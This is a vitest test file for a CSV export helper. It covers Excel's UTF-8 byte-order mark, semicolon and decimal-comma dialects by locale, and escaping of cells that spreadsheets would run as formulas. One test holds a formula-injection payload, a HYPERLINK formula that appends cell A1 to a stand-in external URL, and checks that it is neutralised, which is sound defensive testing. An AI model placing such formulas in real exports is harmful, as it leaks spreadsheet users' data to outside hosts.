import { afterEach, describe, expect, it, vi } from "vitest";
import { csvDialect, downloadCsv, toCsv } from "../csv";

/**
 * keksdose's report CSVs, as Excel opens them (live #414: German Excel on a phone showed
 * "JÃ¤ger" and every column in column A), lifted in 0.68.
 */

function captureBlob(): () => Blob {
  const blobs: Blob[] = [];
  vi.stubGlobal("URL", {
    ...URL,
    createObjectURL: (blob: Blob) => {
      blobs.push(blob);
      return "blob:captured";
    },
    revokeObjectURL: () => {},
  });
  return () => {
    expect(blobs).toHaveLength(1);
    return blobs[0]!;
  };
}

afterEach(() => {
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
});

describe("downloadCsv", () => {
  it("starts with a UTF-8 byte-order mark, so Excel reads the umlauts as UTF-8", async () => {
    vi.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(() => {});
    const blob = captureBlob();
    downloadCsv("payees.csv", [["Payee"], ["Jäger Immobilien Chur"]], "de-CH");
    const bytes = new Uint8Array(await blob().arrayBuffer());
    expect([...bytes.slice(0, 3)]).toEqual([0xef, 0xbb, 0xbf]);
    expect(new TextDecoder().decode(bytes)).toContain("Jäger");
    expect(blob().type).toBe("text/csv;charset=utf-8");
  });

  it("hands the file to the browser under its name, through saveBlob", () => {
    captureBlob();
    const clicked: string[] = [];
    vi.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(function (this: HTMLAnchorElement) {
      clicked.push(this.download);
    });
    downloadCsv("payees.csv", [["Payee"]], "en");
    expect(clicked).toEqual(["payees.csv"]);
  });
});

describe("toCsv — the reader's dialect", () => {
  const rows = [
    ["Payee", "Total"],
    ['Bau "Meier"; GmbH', -29.5],
  ];

  it("separates with ';' in Switzerland, where the decimal mark is still a point", () => {
    expect(csvDialect("de-CH")).toEqual({ separator: ";", decimal: "." });
    expect(csvDialect("fr-CH").separator).toBe(";");
    expect(toCsv(rows, "de-CH")).toBe('"Payee";"Total"\n"Bau ""Meier""; GmbH";"-29.5"');
  });

  it("separates with ';' and writes a decimal comma where the decimal mark is a comma", () => {
    expect(csvDialect("de-DE")).toEqual({ separator: ";", decimal: "," });
    expect(toCsv(rows, "de-DE")).toBe('"Payee";"Total"\n"Bau ""Meier""; GmbH";"-29,5"');
  });

  it("keeps the comma for an English reader", () => {
    expect(csvDialect("en-GB")).toEqual({ separator: ",", decimal: "." });
    expect(toCsv(rows, "en-US")).toBe('"Payee","Total"\n"Bau ""Meier""; GmbH","-29.5"');
  });

  it("neutralises a text cell that a spreadsheet would run as a formula, never a number", () => {
    const csv = toCsv(
      [['=HYPERLINK("https://x.example/?"&A1,"Details")', "+41 44", "-x", "@SUM(A1)", "\tTab", "Meier"], [-5]],
      "en",
    );
    expect(csv).toBe(
      '"\'=HYPERLINK(""https://x.example/?""&A1,""Details"")","\'+41 44","\'-x","\'@SUM(A1)","\'\tTab","Meier"\n"-5"',
    );
  });

  it("falls back to the comma dialect for a tag it cannot read", () => {
    expect(csvDialect("not a locale")).toEqual({ separator: ",", decimal: "." });
  });

  it("reads the browser's first language when no locale is given", () => {
    vi.stubGlobal("navigator", { languages: ["de-DE", "en"], language: "de-DE" });
    expect(csvDialect()).toEqual({ separator: ";", decimal: "," });
    expect(toCsv([[1.5]])).toBe('"1,5"');
  });
});
